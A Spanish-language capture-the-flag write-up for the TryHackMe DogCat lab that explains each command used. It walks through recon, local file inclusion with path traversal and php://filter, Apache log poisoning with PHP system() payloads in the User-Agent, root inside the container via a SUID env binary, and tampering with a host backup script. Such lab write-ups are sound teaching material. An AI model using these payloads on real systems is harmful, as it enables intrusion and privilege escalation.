# Comandos explicados — LAB-024 DogCat

Los comandos de reconocimiento con la IP .79 corresponden a la instancia inicial. La máquina se reinició y la IP cambió a .55; los pasos de explotación se realizaron en esa instancia final. Las URL se muestran como texto y se pueden adaptar a la IP vigente de TryHackMe.

## Reconocimiento

~~~bash
nmap -Pn -sC -sV --top-ports 100 10.66.146.79
~~~

- -Pn evita depender de una respuesta a ping.
- -sC ejecuta los scripts predeterminados de Nmap.
- -sV intenta identificar la versión del servicio.
- --top-ports 100 limita el escaneo a los cien puertos más comunes.

~~~bash
gobuster dir -u http://10.66.146.79 -w /usr/share/wordlists/dirb/common.txt -x php,txt
~~~

Busca directorios y archivos con las extensiones PHP y TXT usando la lista common.txt.

## Leer código y archivos mediante LFI

~~~bash
curl -s 'http://10.65.128.55/?view=dogs/../../../../etc/passwd&ext='
~~~

curl hace la petición HTTP. dogs satisface la comprobación parcial del sitio; ../ sube niveles del sistema de archivos y ext vacío evita añadir .php.

~~~bash
curl -sS 'http://10.65.128.55/?view=php://filter/convert.base64-encode/resource=/var/www/html/dogs/../index'
~~~

El filtro PHP devuelve el archivo como Base64 para evitar que el código PHP se ejecute al leerlo. La fuente decodificada mostró la inclusión insegura.

~~~bash
curl -s 'http://10.65.128.55/?view=dogs/../../../../var/www/flag2_QMW7JvaY2LvK.txt&ext='
~~~

Lee el archivo de la segunda bandera. No se copia el valor de la respuesta en este documento público.

## Envenenar e incluir el access.log

~~~bash
curl -s -A "<?php system('whoami'); ?>" http://10.65.128.55/
~~~

-A asigna el User-Agent. La primera petición escribe el texto PHP en el registro; por sí sola no lo ejecuta.

~~~bash
curl -s 'http://10.65.128.55/?view=dogs/../../../../var/log/apache2/access.log&ext='
~~~

La segunda petición incluye el registro mediante LFI. PHP interpreta el bloque inyectado y muestra www-data.

## Root dentro del contenedor

~~~bash
curl -A "<?php system('/usr/bin/env /bin/bash -p -c id'); ?>" http://10.65.128.55/
curl -s 'http://10.65.128.55/?view=dogs/../../../../var/log/apache2/access.log&ext='
~~~

El User-Agent prepara el comando; la petición LFI siguiente lo ejecuta. /usr/bin/env tenía SUID y Bash con -p conserva los privilegios efectivos. id confirmó euid 0 dentro del contenedor.

## Leer el script de respaldo por LFI

~~~bash
curl -s 'http://10.65.128.55/?view=dogs/../../../../opt/backups/backup.sh&ext='
~~~

La salida confirmó que el script usaba tar para archivar el árbol del contenedor bajo la ubicación de respaldo compartida.

## Obtener el archivo final desde el volumen compartido

El siguiente bloque se registró como User-Agent y se ejecutó al incluir después access.log. Añadió al script de respaldo una copia del archivo del host hacia la carpeta compartida:

~~~bash
curl -A "<?php file_put_contents('/tmp/a.sh','echo cp /root/flag4.txt /root/container/backup/flag4.txt >> /opt/backups/backup.sh'); system('/usr/bin/env /bin/bash -p /tmp/a.sh'); ?>" http://10.65.128.55/
~~~

Después se incluyó access.log, se comprobó backup.sh por LFI y se leyó la ubicación compartida cuando la tarea de respaldo hubo ejecutado:

~~~bash
curl -s 'http://10.65.128.55/?view=dogs/../../../../opt/backups/flag4.txt&ext='
~~~

La respuesta incluyó la cuarta bandera. Los valores de las cuatro banderas no se publican en GitHub; se guardan únicamente en el archivo local privado ignorado por Git.
